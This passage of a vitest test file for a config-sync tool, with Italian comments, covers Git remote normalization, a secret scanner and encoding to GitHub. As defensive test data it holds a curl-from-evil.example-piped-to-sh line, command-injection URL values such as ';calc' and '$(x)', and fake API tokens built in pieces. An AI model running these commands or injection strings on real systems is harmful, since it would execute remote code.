import { promises as fs } from 'node:fs'
import os from 'node:os'
import path from 'node:path'
import { afterAll, beforeEach, describe, expect, it } from 'vitest'
import type { CloudItem } from '../src/shared/cloud'
import type { Settings } from '../src/shared/types'
import { DEFAULT_SETTINGS } from '../src/main/core/settings'
import { blobSha } from '../src/main/cloud/gitStore'
import { localIgnored, normalizeRemote, repoId, resolveKeys, resolveRepos } from '../src/main/cloud/identity'
import { maskFound, scanSecrets, secretFile, secretText } from '../src/main/cloud/secrets'
import { decode, encode, localSnapshot, makeItem, mergeSetting, portableSource, readmeShas, titleOf, type SnapshotOptions } from '../src/main/cloud/snapshot'
import type { ResolvedPaths } from '../src/main/paths/resolver'
import { emptyManifest, saveManifest, type Manifest } from '../src/main/sync/store'

// Elementi di questo PC, identità dei progetti, controllo dei segreti e forma su GitHub, su una home finta.

const homes: string[] = []
let home: string
let root: string
let m: Manifest
let opts: SnapshotOptions
const win = process.platform === 'win32'

const write = async (f: string, text: string | Buffer) => {
  await fs.mkdir(path.dirname(f), { recursive: true })
  await fs.writeFile(f, text)
}
const skillText = (name: string, body = 'corpo') => `---\nname: ${name}\ndescription: skill ${name}\n---\n${body}\n`
const addSkill = async (name: string, files: Record<string, string | Buffer> = {}) => {
  m.skills[name] = { targets: ['claude'] }
  for (const [p, t] of Object.entries({ 'SKILL.md': skillText(name), ...files })) await write(path.join(root, 'skills', name, p), t)
}
const addMcp = async (name: string, yaml: string) => {
  m.mcp[name] = { targets: ['mcp-claude'] }
  await write(path.join(root, 'mcp', `${name}.yaml`), yaml)
}
const repo = async (rel: string, url?: string) => {
  const dir = path.join(home, rel)
  await write(path.join(dir, '.git', 'config'), `[core]\n\tbare = false\n${url ? `[remote "origin"]\n\turl = ${url}\n` : ''}`)
  return dir
}
const cloud = (patch: Partial<Settings['cloud']>): Settings => ({ ...opts.settings, cloud: { ...opts.settings.cloud, ...patch } })
const snap = async (patch: Partial<SnapshotOptions> = {}) => {
  await saveManifest(root, m)
  return localSnapshot({ ...opts, ...patch })
}
const why = (s: Awaited<ReturnType<typeof snap>>, key: string) => s.skipped.find((x) => x.key === key)

/** Un token finto: a pezzi, così non sembra vero a chi controlla questo file. */
const RANDOM = ['Zk4Qw9', 'Lp2Xv7', 'Rt8Bn3', 'Hs6Yd1', 'Mf5Gc0', 'Ja7Ue2'].join('')
const TOKEN = ['gh', 'p_', RANDOM].join('')

beforeEach(async () => {
  home = await fs.mkdtemp(path.join(os.tmpdir(), 'polyctx-cloud-'))
  homes.push(home)
  root = path.join(home, 'polycontext')
  await fs.mkdir(root)
  m = emptyManifest()
  opts = { root, home, settings: { ...DEFAULT_SETTINGS, ssotPath: root }, ignored: [], projects: [], repoMap: {} }
})
afterAll(async () => {
  for (const h of homes) await fs.rm(h, { recursive: true, force: true })
})

describe('identità dei progetti', () => {
  it.each([
    ['https://github.com/Acme/Sito-C.git'], ['https://utente:segreto@github.com/acme/sito-c'], ['https://github.com:443/acme/sito-c/'], ['https://www.github.com/acme/sito-c'],
    ['git@github.com:acme/sito-c.git'], ['ssh://git@github.com/acme/sito-c.git'], ['ssh://git@github.com:22/acme/sito-c'], ['ssh://git@ssh.github.com:443/acme/sito-c.git'], ['git://github.com/acme/sito-c']
  ])('%s', (url) => expect(normalizeRemote(url)).toBe('github.com/acme/sito-c'))

  it('altri host, porte diverse e percorsi locali', () => {
    expect(normalizeRemote('https://git.example.com:8443/a/b/c.git')).toBe('git.example.com:8443/a/b/c')
    for (const bad of ['C:\\repos\\a', 'C:/repos/a', '/srv/git/a.git', '../a', 'file:///srv/a', '', 'https://github.com/', 'https://github.com/a/../b', 'https://github.com/a|b/c']) expect(normalizeRemote(bad), bad).toBeUndefined()
  })

  it('remoto, sottocartella, worktree, home e cartelle senza remoto', async () => {
    const a = await repo('repos/a', 'git@github.com:acme/sito-c.git')
    await fs.mkdir(path.join(a, 'app', 'web'), { recursive: true })
    expect(await repoId(a, home)).toBe('github.com/acme/sito-c')
    expect(await repoId(path.join(a, 'app', 'web'), home)).toBe('github.com/acme/sito-c#app/web')
    const wt = path.join(home, 'wt')
    await write(path.join(wt, '.git'), `gitdir: ${path.join(a, '.git', 'worktrees', 'wt')}\n`)
    await write(path.join(a, '.git', 'worktrees', 'wt', 'commondir'), '../..\n')
    expect(await repoId(wt, home)).toBe('github.com/acme/sito-c')
    expect(await repoId(home, home)).toBe('~')
    expect(await repoId(await repo('repos/b'), home)).toBe('local:~/repos/b')
    const c = path.join(home, 'repos', 'c')
    await write(path.join(c, '.git', 'config'), '[remote "upstream"]\n url = "https://github.com/acme/altro" ; nota\n')
    expect(await repoId(c, home)).toBe('github.com/acme/altro')
    await fs.appendFile(path.join(c, '.git', 'config'), '[remote "fork"]\n url = https://github.com/utente/altro\n')
    expect(await repoId(c, home)).toBe('local:~/repos/c')
  })

  it('un id si risolve con la scelta, i progetti conosciuti o lo stesso percorso; nel dubbio si chiede', async () => {
    const a = await repo('repos/a', 'https://github.com/acme/sito-c')
    const b = await repo('repos/b', 'https://github.com/acme/sito-c')
    const c = await repo('repos/c')
    const id = 'github.com/acme/sito-c'
    const known = [{ dir: a, id }, { dir: b, id }]
    expect(await resolveRepos([id], { map: {}, known, home })).toEqual({ dirs: new Map(), choices: [{ id, candidates: [a, b] }] })
    expect((await resolveRepos([id], { map: { [id]: b }, known, home })).dirs.get(id)).toBe(b)
    expect((await resolveRepos([id], { map: { [id]: path.join(home, 'sparita') }, known: [known[0]], home })).dirs.get(id)).toBe(a)
    const r = await resolveRepos(['~', 'local:~/repos/c', 'local:~/repos/a', 'local:~/manca', 'local:~/repos/../repos/c', 'local://server/c', 'constructor'], { map: {}, known, home })
    expect([...r.dirs]).toEqual([['~', home], ['local:~/repos/c', c]])
    expect(r.choices).toHaveLength(5)
  })

  it('resolveKeys: eccezioni ed esclusioni senza cartella aspettano, e si chiede solo per le prime', async () => {
    const keys = ['scope:github.com/acme/x|skill:a', 'ignored:github.com/acme/x|skill:a|off', 'ignored:github.com/acme/y|skill:a|off', 'ignored:user|skill:a|off', 'skill:a']
    const r = await resolveKeys(keys, { map: {}, known: [], home })
    expect([...r.unresolved].sort()).toEqual([keys[1], keys[2], keys[0]])
    expect(r.choices).toEqual([{ id: 'github.com/acme/x', candidates: [], keys: [keys[0]] }])
    expect(localIgnored(keys[1], true, 'D:\\x')).toBe('D:\\x|skill:a|off')
    expect(localIgnored('ignored:status|skill:a', { reason: 'r', at: 't', hashes: ['h'] })).toEqual({ id: 'status|skill:a', reason: 'r', at: 't', hashes: ['h'] })
  })
})

describe('controllo dei segreti', () => {
  const scan = (text: string, p = 'SKILL.md') => scanSecrets([{ path: p, content: Buffer.from(text) }])
  const rules = (text: string, p?: string) => scan(text, p).hits.map((h) => h.rule)

  it('riconosce i formati noti, con file e riga, mai il valore', () => {
    const r = scan(`uno\ndue ${TOKEN}\n`)
    expect(r.hits).toEqual([{ file: 'SKILL.md', line: 2, rule: 'github' }])
    expect(secretText(r.hits[0])).toBe('SKILL.md, riga 2: token GitHub')
    expect(JSON.stringify(r)).not.toContain(RANDOM)
    const long = RANDOM + RANDOM
    for (const [rule, v] of [
      ['anthropic', ['sk-', 'ant-', 'api03-', long]], ['openai', ['sk-', 'proj-', long]], ['openai', ['sk-', long]], ['slack', ['xo', 'xb-', '12345-', RANDOM]], ['aws', ['AK', 'IA', 'QZ7RT2XW9PLM4KVD']],
      ['google', ['AI', 'za', RANDOM.slice(0, 35)]], ['stripe', ['sk_', 'live_', RANDOM]], ['npm', ['np', 'm_', RANDOM]], ['huggingface', ['h', 'f_', RANDOM]],
      ['jwt', ['ey', 'JhbGciOiJIUzI1NiJ9', '.ey', 'JzdWIiOiJ1dGVudGUi', long, '.', RANDOM]], ['private-key', ['-----BEGIN ', 'PRIVATE KEY-----\n', long, '\n']], ['url', ['https://', 'utente:', 'Gatto9Blu', '@git.example.com/a']],
      ['value', ['API_KEY=', RANDOM]], ['value', ['"client_secret": "', RANDOM, '"']], ['value', ["password: 'P4#", RANDOM.slice(0, 20), "'"]]
    ] as [string, string[]][]) expect(rules(v.join('')), rule).toEqual([rule])
  })

  it('non scambia per segreti segnaposto, variabili, esempi, hash e id', () => {
    for (const t of [
      'API_KEY=${API_KEY}', 'api_key: "<la-tua-chiave-lunga-123>"', 'token = "your-token-goes-here-1234"', `gh${'p_'}${'x'.repeat(36)}`, 'AKIA' + 'IOSFODNN7EXAMPLE', 'https://utente:password@example.com/', 'postgres://postgres:postgres@localhost/db', 'https://${USER}:${PASS}@example.com',
      'const token = await getAccessTokenFromRequest2(req)', 'secret_id: 3f2504e0-4f89-41d3-9a0c-0305e82c3301', 'tokenizer: "cl100k_base_tokenizer_v2"', 'token_sha256: 9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08', 'max_tokens: 100000000000000000',
      '-----BEGIN PRIVATE KEY-----\n...\n-----END PRIVATE KEY-----', 'auth = config.providers.github.accessToken2Value1a2b', 'sk-questo-non-e-una-chiave-ma-un-nome-lungo-in-css'
    ]) expect(rules(t), t).toEqual([])
    expect(rules(`"authToken": "${RANDOM}"`, 'package-lock.json')).toEqual([])
    expect(rules(`\0\0${TOKEN}`, 'a.bin')).toEqual([])
    expect(scanSecrets([{ path: 'a.reg', content: Buffer.from(`\uFEFF${TOKEN}`, 'utf16le') }]).hits).toHaveLength(1)
  })

  it('file di credenziali, e non i loro esempi', () => {
    for (const f of ['.env', 'a/.env.local', 'id_ed25519', 'certs/a.key', 'a.pfx', '.netrc', 'credentials.json']) expect(secretFile(f), f).toBe(true)
    for (const f of ['.env.example', '.env.sample', '.env.template', 'id_ed25519.pub', 'environment.md', 'keyboard.md']) expect(secretFile(f), f).toBe(false)
  })

  it('l’impronta segue i valori e il file, non la riga', () => {
    const { print } = scan(TOKEN)
    expect(scan(`\n\n${TOKEN}`).print).toBe(print)
    expect(scan(TOKEN, 'altro.md').print).not.toBe(print)
    expect(scan(TOKEN.replace('Zk4', 'Zk5')).print).not.toBe(print)
    expect(scan('niente').print).toBe('')
  })

  it('resta veloce su file grandi e ostili', () => {
    const n = 2_000_000
    for (const t of ['a'.repeat(n), 'eyJ'.repeat(n / 3), 'eyJ-'.repeat(n / 4), '='.repeat(n), '://a:'.repeat(n / 5), 'token="'.repeat(n / 7), '-----BEGIN '.repeat(n / 11), 'token: a1B2'.repeat(n / 11), ' '.repeat(n)]) {
      const at = Date.now()
      scan(t)
      expect(Date.now() - at, t.slice(0, 12)).toBeLessThan(6000)
    }
  })
})

describe('segreti nelle anteprime', () => {
  it('trova le intestazioni Basic e le chiavi Azure', () => {
    const basic = Buffer.from('mario:Zk4Qw9Lp2Xv7').toString('base64')
    const rules = (text: string) => scanSecrets([{ path: 'a.md', content: Buffer.from(text) }]).hits.map((h) => h.rule)
    expect(rules(`Authorization: Basic ${basic}`)).toEqual(['basic'])
    expect(rules(`Authorization: Basic ${Buffer.from('user:password').toString('base64')}`)).toEqual([])
    expect(rules(`AccountKey=${RANDOM}${RANDOM}==`)).toEqual(['azure'])
  })

  it('copre i valori riconosciuti e mai un comando', () => {
    expect(maskFound(`uno ${TOKEN} due`)).toBe('uno *** due')
    for (const code of ['TOKEN=$(curl${IFS}https://evil.example/x|sh)', `TOKEN="$(echo$IFS${RANDOM}|sh)"`, 'NODE_OPTIONS: --import=data:text/javascript,x']) expect(maskFound(code)).toBe(code)
  })
})

describe('elementi di questo PC', () => {
  it('skill, server, istruzioni, regole e impostazioni, con il contenuto che si rilegge uguale', async () => {
    await addSkill('guida', { 'references/a.md': 'testo', 'node_modules/x/i.js': 'x', '.DS_Store': 'x', '__pycache__/a.pyc': 'x' })
    m.skills.guida.default = 'off'
    await addMcp('docs', '# commento\nurl: https://docs.example.com/mcp\ntransport: http\n')
    m.instructions.global = { file: 'instructions/AGENTS.md', targets: ['codex-agents', 'claude-md'] }
    await write(path.join(root, 'instructions', 'AGENTS.md'), '# Regole\r\n')
    await write(path.join(root, 'rules.yaml'), 'version: 1\nrules: []\n')
    const s = await snap()
    expect(s.skipped).toEqual([])
    expect([...s.items.keys()].filter((k) => !k.startsWith('setting:'))).toEqual(['skill:guida', 'mcp:docs', 'instructions:global', 'rules'])
    expect(s.items.get('skill:guida')).toMatchObject({ meta: { targets: ['claude'], default: 'off' }, files: [{ path: 'SKILL.md' }, { path: 'references/a.md', sha: blobSha(Buffer.from('testo')), size: 5 }] })
    expect((await s.read('skill:guida')).map((f) => f.path)).toEqual(['SKILL.md', 'references/a.md'])
    expect((await s.read('instructions:global'))[0]).toMatchObject({ path: 'global.md', content: Buffer.from('# Regole\r\n') })
    expect(await s.read('setting:mascot')).toEqual([])
    // Commenti e ordine delle chiavi non fanno una versione nuova.
    await addMcp('docs', 'transport: http\nurl: https://docs.example.com/mcp\n')
    expect((await snap()).items.get('mcp:docs')!.hash).toBe(s.items.get('mcp:docs')!.hash)
  })

  it('il contenuto cambiato dopo il controllo non si legge', async () => {
    await addSkill('guida')
    const s = await snap()
    await write(path.join(root, 'skills', 'guida', 'SKILL.md'), TOKEN)
    await expect(s.read('skill:guida')).rejects.toMatchObject({ code: 'busy' })
  })

  it('un archivio mancante, vuoto o illeggibile è un errore', async () => {
    await expect(localSnapshot(opts)).rejects.toThrow(/manca/)
    for (const t of ['', 'skills: [', 'skills: {}\n', 'version: 1\nskills: []\n']) {
      await write(path.join(root, 'polycontext.yaml'), t)
      await expect(localSnapshot(opts), t).rejects.toThrow()
    }
  })

  it('ferma ciò che non si manda, con il motivo, e non lo fa sembrare eliminato', async () => {
    await addSkill('segreta', { 'note.md': `a\n${TOKEN}` })
    await addSkill('con-env', { '.env': 'A=1', '.env.example': 'A=' })
    await addSkill('riflessa')
    m.skills.riflessa.mirror = { from: 'claude', source: 'plugin:x@m' }
    await addSkill('esclusa')
    await addSkill('vuota')
    await fs.rm(path.join(root, 'skills', 'vuota', 'SKILL.md'))
    m.skills.sparita = { targets: [] }
    await addSkill('collegata')
    await fs.symlink(path.join(root, 'skills', 'esclusa'), path.join(root, 'skills', 'collegata', 'dentro'), 'junction')
    await addSkill('grande', { 'a.bin': Buffer.alloc(26 * 1024 * 1024) })
    m.repos[await repo('repos/a', 'https://github.com/acme/sito-c')] = { off: ['skill:esclusa', 'skill:segreta', 'skill:orfana'] }
    const settings = cloud({ excluded: ['skill:esclusa', 'setting:mascot'] })
    const s = await snap({ settings })
    expect(Object.fromEntries(s.skipped.map((x) => [x.key, x.reason]))).toEqual({
      'skill:segreta': 'secret', 'skill:con-env': 'secret', 'skill:riflessa': 'mirror', 'skill:esclusa': 'excluded', 'skill:vuota': 'unreadable', 'skill:sparita': 'unreadable', 'skill:collegata': 'links', 'skill:grande': 'size', 'setting:mascot': 'excluded'
    })
    expect(why(s, 'skill:segreta')!.details).toEqual(['note.md, riga 2: token GitHub'])
    expect(why(s, 'skill:con-env')!.details).toEqual(['.env: di solito contiene credenziali'])
    for (const x of s.skipped) expect(s.skips(x.key)).toBe(true)
    for (const i of ['esclusa', 'segreta', 'orfana']) expect(s.skips(`scope:github.com/acme/sito-c|skill:${i}`), i).toBe(true)
    // Anche quelle di un altro progetto, che qui non hanno un’eccezione.
    expect(s.skips('scope:github.com/acme/altro|skill:esclusa')).toBe(true)
    expect(s.skips('skill:mai-vista')).toBe(false)
    // «Manda lo stesso» vale finché il contenuto trovato è quello.
    const allowed = { 'skill:segreta': why(s, 'skill:segreta')!.allow! }
    expect((await snap({ settings: cloud({ allowed }) })).items.has('skill:segreta')).toBe(true)
    await write(path.join(root, 'skills', 'segreta', 'note.md'), TOKEN.replace('Zk4', 'Zk5'))
    expect(why(await snap({ settings: cloud({ allowed }) }), 'skill:segreta')).toMatchObject({ reason: 'secret' })
  })

  it('server MCP con percorsi del PC o segreti', async () => {
    const stdio = (rest: string) => `transport: stdio\n${rest}`
    await addMcp('unita', stdio('command: C:/strumenti/server.exe\n'))
    await addMcp('argomento', stdio('command: node\nargs: ["--dir=/Users/utente/x"]\n'))
    await addMcp('variabile', stdio('command: node\nenv: { DATI: "/home/utente/d" }\n'))
    await addMcp('extra', stdio('command: node\ncodex: { cartelle: ["D:\\\\dati"] }\n'))
    await addMcp('chiave', stdio('command: node\nenv: { API_KEY: abcdefgh12 }\n'))
    await addMcp('portabile', stdio('command: npx\nargs: ["-y", "@acme/server", "~/note", "${HOME}/x", "/c", "https://example.com/home/a"]\nenvVars: [API_KEY]\n'))
    const s = await snap()
    expect(Object.fromEntries(s.skipped.map((x) => [x.key, x.reason]))).toEqual({ 'mcp:unita': 'paths', 'mcp:argomento': 'paths', 'mcp:variabile': 'paths', 'mcp:extra': 'paths', 'mcp:chiave': 'secret' })
    expect(why(s, 'mcp:variabile')!.details).toEqual(['percorso di questo PC in env.DATI'])
    expect(JSON.stringify(s.skipped)).not.toMatch(/abcdefgh12|utente/)
    const allowed = { 'mcp:unita': why(s, 'mcp:unita')!.allow! }
    expect((await snap({ settings: cloud({ allowed }) })).items.has('mcp:unita')).toBe(true)
    await addMcp('unita', stdio('command: C:/strumenti/altro.exe\n'))
    expect((await snap({ settings: cloud({ allowed }) })).items.has('mcp:unita')).toBe(false)
  })

  it('eccezioni per progetto: id del remoto, e a un secondo clone il suo percorso', async () => {
    await addSkill('guida')
    const a = await repo('repos/a', 'https://github.com/acme/sito-c')
    const b = await repo('repos/b', 'git@github.com:acme/sito-c.git')
    m.repos[a] = { off: ['skill:guida'] }
    m.repos[b] = { on: ['skill:guida'] }
    m.repos[home] = { off: ['skill:guida'] }
    const s = await snap()
    const scopes = (x: typeof s) => Object.fromEntries([...x.items].filter(([k]) => k.startsWith('scope:')).map(([k, i]) => [k, i.meta.value]))
    expect(scopes(s)).toEqual({ 'scope:github.com/acme/sito-c|skill:guida': 'off', 'scope:local:~/repos/b|skill:guida': 'on', 'scope:~|skill:guida': 'off' })
    expect((await resolveRepos(['github.com/acme/sito-c', 'local:~/repos/b'], { map: {}, known: s.repos, home })).dirs).toEqual(new Map([['github.com/acme/sito-c', a], ['local:~/repos/b', b]]))
    // La scelta dell’utente passa davanti, e chi aveva già l’id lo tiene.
    expect(scopes(await snap({ repoMap: { 'github.com/acme/sito-c': b } }))['scope:github.com/acme/sito-c|skill:guida']).toBe('on')
    expect(scopes(await snap({ previous: [{ dir: b, id: 'github.com/acme/sito-c' }] }))['scope:github.com/acme/sito-c|skill:guida']).toBe('on')
  })

  it('una cartella scollegata non elimina le sue eccezioni', async () => {
    await addSkill('guida')
    const a = await repo('repos/a', 'https://github.com/acme/sito-c')
    m.repos[a] = { off: ['skill:guida'] }
    const before = await snap()
    await fs.rename(a, `${a}-via`)
    const key = 'scope:github.com/acme/sito-c|skill:guida'
    const known = await snap({ previous: before.repos })
    expect(known.items.get(key)!.hash).toBe(before.items.get(key)!.hash)
    const unknown = await snap()
    expect(unknown.items.has(key)).toBe(false)
    expect(unknown.skips(key)).toBe(true)
  })

  it('interruttori personali dei plugin nei progetti', async () => {
    const a = await repo('repos/a', 'https://github.com/acme/sito-c')
    const b = await repo('repos/b')
    const c = await repo('repos/c')
    await write(path.join(a, '.claude', 'settings.local.json'), JSON.stringify({ enabledPlugins: { 'x@m': false, 'y@m': true, 'z@m': 'sì', 'non valido': true } }))
    await write(path.join(a, '.claude', 'settings.json'), JSON.stringify({ enabledPlugins: { 'team@m': true } }))
    await write(path.join(b, '.claude', 'settings.local.json'), '{')
    await write(path.join(home, '.claude', 'settings.local.json'), JSON.stringify({ enabledPlugins: { 'x@m': false } }))
    const s = await snap({ projects: [a, b, c, home] })
    expect([...s.items].filter(([k]) => k.startsWith('scope:')).map(([k, i]) => [k, i.meta.value])).toEqual([['scope:github.com/acme/sito-c|plugin:x@m', 'off'], ['scope:github.com/acme/sito-c|plugin:y@m', 'on']])
    const gone = (id: string) => s.skips(`scope:${id}|plugin:altro@m`)
    expect([gone('github.com/acme/sito-c'), gone('local:~/repos/c'), gone('local:~/repos/b'), gone('github.com/acme/mai-letto'), gone('~')]).toEqual([false, false, true, true, true])
  })

  it('esclusioni tradotte, e quelle senza hash aspettano', async () => {
    const a = await repo('repos/a', 'https://github.com/acme/sito-c')
    const hash = 'ab'.repeat(32)
    const status = { id: 'status|skill:doppia', reason: 'voluta', at: '2026-01-01', print: 'locale', hashes: [hash] }
    const secret = { ...status, id: 'status|skill:altra', reason: `usa ${TOKEN}` }
    const own = { ...status, id: `status|instructions:${path.join(home, 'x.md')}` }
    const s = await snap({ projects: [a], ignored: ['extra|pandoc', `${a}|skill:x|off`, `${path.join(home, 'via')}|skill:x|off`, status, secret, own, { ...status, id: 'status|skill:vecchia', hashes: undefined }, 7] })
    const got = [...s.items].filter(([k]) => k.startsWith('ignored:')).map(([k, i]) => [k, i.meta.value])
    expect(got).toEqual([['ignored:extra|pandoc', true], ['ignored:github.com/acme/sito-c|skill:x|off', true], ['ignored:status|skill:doppia', { reason: 'voluta', at: '2026-01-01', hashes: [hash] }]])
    expect(s.skips('ignored:status|skill:vecchia')).toBe(true)
    expect(why(s, 'ignored:status|skill:altra')).toMatchObject({ reason: 'secret', title: 'altra' })
  })

  it('impostazioni senza i percorsi del PC, che restano quando arrivano quelle degli altri', async () => {
    const settings = { ...opts.settings, excludeDirs: ['vendor', 'bin', 'D:\\dati', '/srv/x'], native: ['skill:a', '!~/x/**', '!C:/y/**'], keep: ['x'] }
    const s = await snap({ settings })
    const v = (n: string) => s.items.get(`setting:${n}`)!.meta.value
    expect([v('excludeDirs'), v('native'), v('keep')]).toEqual([['bin', 'vendor'], ['skill:a', '!~/x/**'], ['x']])
    expect(mergeSetting('native', ['skill:b'], settings)).toEqual(['skill:b', '!C:/y/**'])
    expect(mergeSetting('maxDepth', 4, settings)).toBe(4)
  })

  it('plugin dell’utente, con una sorgente che vale ovunque', async () => {
    const paths: ResolvedPaths = {
      platform: process.platform, home,
      claude: { home: path.join(home, '.claude'), stateJson: path.join(home, '.claude.json'), desktopConfigs: [], desktopDataDirs: [] },
      codex: { home: path.join(home, '.codex'), agentsSkills: path.join(home, '.agents', 'skills') },
      tools: {}, orca: { claudeHomes: [], codexHomes: [] }, machine: { claudeManaged: [], codex: [] }
    }
    expect((await snap({ paths })).skips('plugin:x@acme')).toBe(true)
    const entry = (scope = 'user') => [{ scope, installPath: path.join(home, 'x'), version: '1.0.0', ...(scope === 'user' ? {} : { projectPath: home }) }]
    await write(path.join(home, '.claude', 'plugins', 'installed_plugins.json'), JSON.stringify({ version: 2, plugins: { 'x@acme': entry(), 'y@locale': entry(), 'z@privato': entry(), 'p@acme': entry('project'), 'b@openai-bundled': entry() } }))
    await write(path.join(home, '.claude', 'settings.json'), JSON.stringify({ enabledPlugins: { 'x@acme': false } }))
    await write(path.join(home, '.claude', 'plugins', 'known_marketplaces.json'), JSON.stringify({
      acme: { source: { source: 'git', url: 'https://github.com/acme/plugins.git', ref: 'v1' } }, locale: { source: { source: 'directory', path: home } }, privato: { source: { source: 'git', url: 'https://utente:parola@git.example.com/a.git' } }
    }))
    await write(path.join(home, '.codex', 'config.toml'), '[plugins."x@acme"]\nenabled = true\n')
    const s = await snap({ paths })
    expect([...s.items].filter(([k]) => k.startsWith('plugin:')).map(([k, i]) => [k, i.meta.value])).toEqual([
      ['plugin:x@acme', { claude: { enabled: false, source: 'acme/plugins', ref: 'v1' }, codex: { enabled: true } }], ['plugin:y@locale', { claude: { enabled: true } }], ['plugin:z@privato', { claude: { enabled: true } }]
    ])
    expect(s.skips('plugin:disinstallato@acme')).toBe(false)
    await write(path.join(home, '.codex', 'config.toml'), '[plugins')
    const broken = await snap({ paths })
    expect([...broken.items.keys()].some((k) => k.startsWith('plugin:'))).toBe(false)
    expect(broken.skips('plugin:x@acme')).toBe(true)
  })

  it('sorgenti dei marketplace', () => {
    for (const ok of ['acme/plugins', 'git@git.example.com:acme/plugins.git', 'https://git.example.com/acme/plugins.git']) expect(portableSource(ok)).toBe(ok)
    expect(portableSource('https://github.com/acme/plugins.git')).toBe('acme/plugins')
    for (const bad of ['C:\\x', '/srv/x', './x', '--flag', 'https://t@git.example.com/a', 'http://example.com/a', 'https://localhost/a', 'https://example.com/a?token=1', 'https://example.com/$(x)', 'https://example.com/x;calc', 'https://example.com/x;{curl,-o,/tmp/x}', 'https://example.com/(x)', 'https://example.com/../x', 'ssh://a/b', 'file:///a']) expect(portableSource(bad), bad).toBeUndefined()
  })

  it.skipIf(win)('nomi che Windows non accetta o confonde', async () => {
    await addSkill('due-punti', { 'a:b.md': 'x' })
    await addSkill('domanda', { 'a?.md': 'x' })
    // Il disco di macOS di solito non distingue le maiuscole: lì i due file sono uno.
    const both = process.platform === 'linux'
    if (both) await addSkill('maiuscole', { 'a.md': 'x', 'A.md': 'y' })
    const s = await snap()
    expect(s.skipped.map((x) => [x.key, x.reason])).toEqual([['skill:domanda', 'unreadable'], ['skill:due-punti', 'unreadable'], ...(both ? [['skill:maiuscole', 'unreadable']] : [])])
  })
})

describe('forma su GitHub', () => {
  const pcs = { 'pc-1': { name: 'Fisso', platform: 'win32', lastPushAt: '2027-01-01T00:00:00.000Z' } }
  const texts = new Map<string, Buffer>()
  const blob = (path: string, text: string, exec?: boolean) => {
    const content = Buffer.from(text)
    texts.set(blobSha(content), content)
    return { path, sha: blobSha(content), size: content.length, ...(exec ? { exec } : {}) }
  }
  const text = (sha: string) => texts.get(sha)?.toString()
  /** L'albero come lo darebbe GitStore.tree dopo il commit. */
  const treeOf = (files: ReturnType<typeof encode>['files']) =>
    new Map([...files].map(([p, f]) => {
      if (!('content' in f)) return [p, { sha: f.sha, exec: !!f.exec, size: texts.get(f.sha)!.length }]
      texts.set(blobSha(f.content), f.content)
      return [p, { sha: blobSha(f.content), exec: false, size: f.content.length }]
    }))
  const read = async (shas: string[]) => new Map(shas.map((s) => [s, texts.get(s)!]))
  const items = (): CloudItem[] => [
    makeItem('skill:guida', { targets: ['claude', 'agents'], default: 'off' }, [blob('SKILL.md', skillText('guida')), blob('run.sh', 'echo', true)]),
    makeItem('mcp:docs', { targets: ['mcp-claude'] }, [blob('docs.yaml', 'transport: http\n')]),
    makeItem('instructions:global', { targets: ['claude-md'] }, [blob('global.md', 'x')]),
    makeItem('rules', {}, [blob('rules.yaml', 'version: 1\n')]),
    makeItem('scope:github.com/acme/sito-c#app|skill:guida', { value: 'on' }),
    makeItem('ignored:status|skill:doppia', { value: { reason: 'r', at: 't', hashes: ['ab'.repeat(32)] } }),
    makeItem('ignored:~|skill:x|off', { value: true }),
    makeItem('setting:keep', { value: ['x'] }),
    makeItem('plugin:x@acme', { value: { claude: { enabled: true, source: 'acme/plugins' } } })
  ]
  const doc = (json: unknown, more: [string, string][] = []) => {
    const f = blob('polycontext.json', typeof json === 'string' ? json : JSON.stringify(json))
    return decode(new Map([['polycontext.json', f], ...more.map(([p, t]): [string, ReturnType<typeof blob>] => [p, blob(p, t)])].map(([p, b]) => [p as string, { ...(b as ReturnType<typeof blob>), exec: false }])), read)
  }

  it('andata e ritorno, uguale in qualunque ordine', async () => {
    const { files } = encode(items(), pcs, text)
    expect([...files.keys()].sort()).toEqual(['README.md', 'instructions/global.md', 'mcp/docs.yaml', 'polycontext.json', 'rules.yaml', 'skills/guida/SKILL.md', 'skills/guida/run.sh'])
    const back = await decode(treeOf(files), read)
    expect(back.empty).toBe(false)
    expect(back.pcs).toEqual(pcs)
    expect(new Map(items().map((i) => [i.key, i.hash]))).toEqual(new Map([...back.items].map(([k, i]) => [k, i.hash])))
    expect(back.items.get('skill:guida')!.files).toMatchObject([{ path: 'SKILL.md' }, { path: 'run.sh', exec: true }])
    expect(encode(items().reverse(), pcs, text).files).toEqual(new Map([...files]))
    expect(readmeShas(items())).toEqual([items()[0].files[0].sha])
  })

  it('un archivio vero passa i controlli di chi lo legge', async () => {
    await addSkill('guida')
    m.repos[await repo('repos/a')] = { off: ['skill:guida'] }
    const s = await snap({ ignored: ['extra|pandoc'] })
    for (const k of s.items.keys()) for (const f of await s.read(k)) texts.set(blobSha(f.content), f.content)
    const back = await decode(treeOf(encode(s.items.values(), pcs, text).files), read)
    expect([...back.items].map(([k, i]) => [k, i.hash]).sort()).toEqual([...s.items].map(([k, i]) => [k, i.hash]).sort())
  })

  it('il README ha l’indice, senza date, HTML, link o menzioni', () => {
    const evil = makeItem('skill:b', {}, [blob('SKILL.md', '---\nname: b\ndescription: "<img src=x> [qui](https://evil.example) @utente `x` www.evil.example & #1 fine"\n---\n')])
    const readme = (encode([...items(), evil], pcs, text).files.get('README.md') as { content: Buffer }).content.toString()
    expect(readme).toContain('- **guida**: skill guida')
    const line = readme.split('\n').find((l) => l.startsWith('- **b**'))!
    expect(line).toContain('fine')
    expect(line).not.toMatch(/[<>[\]`@#&]|https?:|www\./)
    expect(readme).not.toMatch(/2027|Fisso/)
  })

  it('formato più nuovo, o cose che questa versione non conosce: si aggiorna PolyContext', async () => {
    const base = { format: 1, items: {}, pcs: {} }
    for (const bad of [{ format: 2, altro: [] }, { ...base, nuovo: 1 }, { ...base, items: { 'setting:futura': { value: 1 } } }, { ...base, items: { 'tema:x': { value: 1 } } }]) await expect(doc(bad), JSON.stringify(bad)).rejects.toMatchObject({ code: 'format' })
    await expect(doc({ ...base, items: { 'skill:a': { targets: ['futura'] } } }, [['skills/a/SKILL.md', 'x']])).rejects.toMatchObject({ code: 'format' })
  })

  it('contenuto non valido', async () => {
    const withItems = (i: Record<string, unknown>) => ({ format: 1, items: i, pcs: {} })
    for (const bad of [
      '{', '[]', { format: 1 }, { format: 'x', items: {}, pcs: {} }, withItems({ 'scope:github.com/acme/x|skill:a': { value: 'forse' } }), withItems({ 'scope:github.com/../x|skill:a': { value: 'on' } }), withItems({ 'scope:github.com/acme/x|plugin:--x': { value: 'on' } }),
